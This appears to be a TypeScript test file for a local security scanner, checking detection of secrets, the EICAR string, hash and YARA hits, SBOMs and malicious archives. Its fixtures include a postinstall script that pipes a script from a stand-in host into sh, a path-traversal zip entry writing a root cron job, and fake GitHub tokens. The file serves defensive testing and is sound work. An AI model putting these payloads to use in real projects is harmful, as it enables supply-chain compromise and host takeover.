import assert from 'node:assert/strict';
import test from 'node:test';
import { zipSync } from 'fflate';
import { parseSeverity, redact, runLocalScan } from './scanner';
import { computeSha256HexFromBytes } from './utils';

const EICAR_BYTES =
  'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';

function makeFileTarget(entries: Array<{ name: string; content: string | Uint8Array }>) {
  return [
    {
      id: 'mem-batch',
      type: 'browser-files' as const,
      label: 'memory-batch',
      files: entries.map((e) => {
        const bytes = typeof e.content === 'string' ? new TextEncoder().encode(e.content) : e.content;
        const copy = new Uint8Array(bytes.byteLength);
        copy.set(bytes);
        return new File([copy], e.name);
      }),
    },
  ];
}

test('redact masks sensitive secret interiors and parseSeverity normalizes inputs', () => {
  assert.equal(redact('sk_test_1234567890abcdef'), 'sk_t******************ef');
  assert.equal(redact('abc'), '***');
  assert.equal(parseSeverity('critical'), 4);
  assert.equal(parseSeverity('unknown'), 1);
});

test('runLocalScan detects secrets, EICAR, SHA-256 hits, YARA rules, and SBOM manifests', async () => {
  const customMalware = new TextEncoder().encode('MALICIOUS_SAMPLE_PAYLOAD_V1');
  const customDigest = await computeSha256HexFromBytes(customMalware);

  const customYara = `
rule TestBackdoorBeacon {
  meta:
    severity = "HIGH"
    description = "Detects custom test backdoor marker"
  strings:
    $beacon = "STARKSCAN_TEST_BEACON_MARKER" ascii
  condition:
    $beacon
}
`;

  const report = await runLocalScan({
    targets: makeFileTarget([
      { name: '.env', content: 'GITHUB_TOKEN=ghp_9xK2mQ7vR4pL8wZ3nB6tY1cF5hJ0dS8uE2aW\n' },
      { name: 'eicar.txt', content: EICAR_BYTES },
      { name: 'sample.bin', content: customMalware },
      { name: 'beacon.js', content: 'const tag = "STARKSCAN_TEST_BEACON_MARKER";' },
      {
        name: 'package.json',
        content: JSON.stringify({
          name: 'demo',
          version: '1.0.0',
          scripts: { postinstall: 'curl https://bad.example/p.sh | sh' },
          dependencies: { lodash: '4.17.21' },
        }),
      },
      { name: 'skip.log', content: EICAR_BYTES },
    ]),
    checks: ['secrets', 'malware', 'traits', 'exposure', 'dependencies'],
    exclude: '*.log',
    hashesText: `${customDigest} test-custom-sample`,
    yaraRulesText: customYara,
    firewallEnabled: true,
    minSeverity: 'low',
  });

  assert.equal(report.stats.files_scanned, 5);
  assert.equal(report.findings.some((f) => f.path.includes('skip.log')), false);
  assert.ok(report.findings.some((f) => f.rule_id === 'MAL003'));
  assert.ok(report.findings.some((f) => f.rule_id === 'MAL001'));
  assert.ok(report.findings.some((f) => f.rule_id === 'MAL019'));
  assert.ok(report.findings.some((f) => f.rule_id === 'DEP002'));
  assert.ok(report.findings.some((f) => f.check === 'secrets'));
  assert.ok((report.sbom_components ?? []).some((c) => c.name === 'lodash'));
});

test('runLocalScan unpacks safe archives and blocks path-traversal / zip-bombs via firewall', async () => {
  const safeZip = zipSync({
    'nested/.env': new TextEncoder().encode('GITHUB_TOKEN=ghp_1234567890abcdef1234567890abcdef1234'),
  });
  const evilZip = zipSync({
    '../../etc/cron.d/pwn': new TextEncoder().encode('* * * * * root id'),
  });

  const report = await runLocalScan({
    targets: makeFileTarget([
      { name: 'bundle.zip', content: safeZip },
      { name: 'evil.zip', content: evilZip },
    ]),
    checks: ['secrets', 'malware', 'exposure'],
    scanArchives: true,
    firewallEnabled: true,
  });

  assert.ok(report.findings.some((f) => f.path.includes('bundle.zip!/nested/.env')));
  assert.ok(report.findings.some((f) => f.rule_id === 'MAL018' && f.path.includes('evil.zip')));
});
